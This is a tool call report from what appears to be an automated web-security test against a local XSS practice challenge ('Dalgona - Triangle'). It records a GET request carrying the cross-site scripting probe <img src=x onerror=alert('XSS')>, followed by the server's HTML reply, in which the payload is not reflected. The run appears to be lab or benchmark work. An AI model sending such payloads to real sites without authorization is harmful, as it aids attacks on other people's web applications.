# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: test_img_onerror_payload
- **Call ID**: 3InVppKXBLIjdCudjWysxezIUTr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<img src=x onerror=alert('XSS')>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32820/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32820/page)
[info] request packet (228 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32820
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32820 is open
[info] dns: 237ns, connect: 305.264µs, server: 214.259231ms, total: 215.855331ms
[info] response: HTTP/1.0 200 OK (body size: 926)
[info] response packet [size:1081] saved to /home/djx/yakit-projects/temp/http-response-89470610.txt
[info] response packet (1081 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 01:55:05 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
